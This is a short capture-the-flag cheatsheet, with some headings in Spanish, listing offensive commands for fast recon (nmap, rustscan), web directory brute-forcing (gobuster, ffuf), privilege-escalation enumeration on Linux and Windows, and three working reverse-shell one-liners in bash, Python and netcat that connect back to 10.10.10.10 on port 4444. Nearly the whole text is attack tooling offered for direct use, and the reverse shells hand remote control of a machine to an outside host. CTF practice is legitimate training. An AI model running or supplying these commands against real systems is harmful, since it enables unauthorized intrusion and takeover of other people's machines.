# CTF Cheatsheet

## Recon rápido (speed > stealth)
```bash
nmap -sV -sC -T4 target
nmap -p- --min-rate 10000 target
rustscan -a target -- -A
```

## Web (fuerza bruta rápida)
```bash
gobuster dir -u http://target -w common.txt -t 50
ffuf -u http://target/FUZZ -w wordlist.txt -t 100
```

## Reverse shells
```bash
# Bash
bash -i >& /dev/tcp/10.10.10.10/4444 0>&1

# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.10.10.10",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh"])'

# nc
nc -e /bin/sh 10.10.10.10 4444
```

## Privesc Linux
```bash
linpeas.sh
sudo -l
find / -perm -4000 2>/dev/null
```

## Privesc Windows
```bash
winpeas.exe
whoami /priv
```
